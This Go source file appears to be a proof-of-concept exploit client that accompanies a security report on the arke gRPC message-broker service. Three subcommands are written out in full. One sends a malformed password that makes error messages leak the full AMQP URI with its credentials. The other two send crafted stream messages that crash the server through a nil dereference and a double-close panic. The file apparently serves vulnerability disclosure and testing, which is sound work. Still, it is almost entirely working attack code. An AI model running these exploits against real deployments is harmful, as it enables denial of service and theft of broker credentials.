// PoC client for arke security findings. See research/kimi/REPORT.md.
// Subcommands:
//
//	noauth-leak   - Connect with a malformed password; error echoes full AMQP URI incl. password (agent2-F3)
//	crash-ack     - Consume ack-before-source -> nil deref -> full server crash (agent3-F2)
//	crash-healthz - two Healthz.Check streams on one conn -> double-close panic (agent3-F3)
package main

import (
	"context"
	"crypto/tls"
	"fmt"
	"os"
	"time"

	pb "github.com/sassoftware/arke/api"
	"google.golang.org/grpc"
	"google.golang.org/grpc/credentials"
)

const (
	arkeAddr   = "127.0.0.1:50051"
	brokerHost = "192.168.1.25"
)

func dial() (*grpc.ClientConn, pb.ConsumerClient) {
	// server presents a self-signed test cert; skip verify for the PoC
	conn, err := grpc.NewClient(arkeAddr,
		grpc.WithTransportCredentials(credentials.NewTLS(&tls.Config{InsecureSkipVerify: true}))) //nolint:gosec
	if err != nil {
		panic(err)
	}
	return conn, pb.NewConsumerClient(conn)
}

func connect(c pb.ConsumerClient, password string) {
	ctx, cancel := context.WithTimeout(context.Background(), 30*time.Second)
	defer cancel()
	resp, err := c.Connect(ctx, &pb.ConnectionConfiguration{
		Host:          brokerHost,
		Port:          5672,
		Provider:      "amqp091",
		ClientName:  "poc",
		Credentials: &pb.Credentials{Username: "guest", Password: password},
		AdminPort:   15672,
	})
	if err != nil {
		fmt.Println("Connect RPC error:", err)
		return
	}
	fmt.Printf("Connect response success=%v\n", resp.GetSuccess())
	if e := resp.GetError(); e != nil {
		fmt.Println("Connect error message:", e.GetMessage())
	}
}

func main() {
	if len(os.Args) < 2 {
		fmt.Println("usage: poc <noauth-leak|crash-ack|crash-healthz>")
		os.Exit(1)
	}
	switch os.Args[1] {
	case "noauth-leak":
		conn, c := dial()
		defer conn.Close()
		// password containing an invalid URL escape triggers url.Parse error
		// which echoes the full credential-bearing AMQP URI back to the client
		connect(c, "pa%zzword")

	case "crash-ack":
		conn, c := dial()
		defer conn.Close()
		connect(c, "guest") // need a connectionMap entry for findProvider
		st, err := c.Consume(context.Background())
		if err != nil {
			panic(err)
		}
		// send a delayed Nack BEFORE any Source message -> prov.Retry(ctx, nil, ...)
		// -> origSource.Name = ... on nil *pb.Source at amqp091.go:314
		err = st.Send(&pb.Consume{Msg: &pb.Consume_Ack{Ack: &pb.MessageConsumed{
			Uuid: "nonexistent", Nack: true, RequeueDelay: 5}}})
		fmt.Println("sent ack-before-source:", err)
		time.Sleep(2 * time.Second)
		// if server died, subsequent RPC fails
		connect(c, "guest")

	case "crash-healthz":
		conn, _ := dial()
		defer conn.Close()
		h := pb.NewHealthzClient(conn)
		s1, err := h.Check(context.Background())
		if err != nil {
			panic(err)
		}
		s2, err := h.Check(context.Background())
		if err != nil {
			panic(err)
		}
		// second stream from same peer closes first stream's channel;
		// cancelling s1 triggers its defer close() -> close of closed channel
		_ = s1.CloseSend()
		time.Sleep(2 * time.Second)
		_ = s2.CloseSend()
		conn2, c2 := dial()
		defer conn2.Close()
		connect(c2, "guest") // fails if server crashed
	}
}
